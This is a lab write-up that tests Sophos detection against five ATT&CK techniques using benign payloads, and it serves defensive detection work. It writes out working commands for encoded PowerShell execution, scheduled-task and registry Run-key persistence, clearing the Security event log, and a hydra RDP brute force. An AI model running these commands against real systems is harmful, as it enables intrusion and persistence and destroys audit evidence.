# Attack Simulation — Native Commands

> ⚠️ Lab only. Benign payloads (`calc.exe`, `Write-Host`). Snapshot taken before attacks.
> Windows commands ran in PowerShell as Administrator on `DESKTOP-TRF9U79`; Kali commands on 10.10.10.20.

---

## Attack 01 — Encoded PowerShell · T1059.001 / T1027.010

**What an attacker gets:** the real command is hidden in Base64, so a quick glance at the process list or the command line doesn't reveal intent.

```powershell
$cmd     = 'Write-Host "Sophos lab test - T1027 encoded command"'
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
powershell.exe -EncodedCommand $encoded
```

| Part | Meaning |
|---|---|
| `[Text.Encoding]::Unicode.GetBytes()` | PowerShell expects UTF-16LE bytes |
| `ToBase64String` | Turns the bytes into Base64 text |
| `-EncodedCommand` | Tells PowerShell to decode and run it |

Run window: **2026-12-02 21:59:42 → 22:01:48 EST**. Sophos alert: **none**. Found by hunting.

---

## Attack 02 — Scheduled task persistence · T1053.005

```cmd
schtasks /create /tn LabUpdaterT1053 /tr calc.exe /sc onlogon
```

| Part | Meaning |
|---|---|
| `/tn LabUpdaterT1053` | Task name (an innocent-looking "updater") |
| `/tr calc.exe` | What runs (a stand-in for malware) |
| `/sc onlogon` | Runs every time a user logs on, so it survives reboot |

Sophos alert: **none**. Found by hunting.

---

## Attack 03 — Registry Run key · T1547.001

```cmd
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabRunKeyT1547 /d calc.exe /f
```

| Part | Meaning |
|---|---|
| `HKCU\…\Run` | Programs listed here start at user logon |
| `/v LabRunKeyT1547` | Value name |
| `/d calc.exe` | Program to launch |
| `/f` | Force, with no prompt |

Sophos alert: **3 detections**.

---

## Attack 04 — Clear Windows Security log · T1070.001

```cmd
wevtutil cl Security
```

| Part | Meaning |
|---|---|
| `wevtutil` | Built-in Windows Event Log utility |
| `cl Security` | Clears the Security log, which wipes logon and audit evidence |

Leaves **Event 1102** ("The audit log was cleared"). Sophos alert: **"Windows Security Event Log Cleared"**.

---

## Attack 05 — RDP brute force · T1110.001

### 5a. Target preparation (Windows)
```cmd
net user labvictim P@ssw0rd123! /add
net localgroup "Remote Desktop Users" labvictim /add
```
> Throwaway lab account with a deliberately weak password, used only inside the isolated lab. It is removed in Cleanup below. Never reuse it.

Sophos alert: **5 detections** (account creation / group change).

### 5b. Reconnaissance (Kali)
```bash
nmap -Pn -p 3389 10.10.10.10
```
| Part | Meaning |
|---|---|
| `-Pn` | Skip host discovery (ICMP may be blocked) |
| `-p 3389` | Check only the RDP port |

### 5c. Capture (Kali)
Wireshark on **`eth1`** (internal adapter), saved as `rdp_bruteforce.pcap`.

### 5d. Brute force (Kali)
```bash
hydra -l labvictim -P passwords.txt rdp://10.10.10.10
```
| Part | Meaning |
|---|---|
| `-l labvictim` | Single username |
| `-P passwords.txt` | Small custom wordlist of guesses |
| `rdp://10.10.10.10` | Protocol module + target |

Result: hydra recovered the password for `labvictim`. The host logged **10 × Event 4625** from 10.10.10.20.

---

## Cleanup

```cmd
schtasks /delete /tn LabUpdaterT1053 /f
reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LabRunKeyT1547 /f
net user labvictim /delete
```
Or restore the `01-sophos-baseline` snapshot.
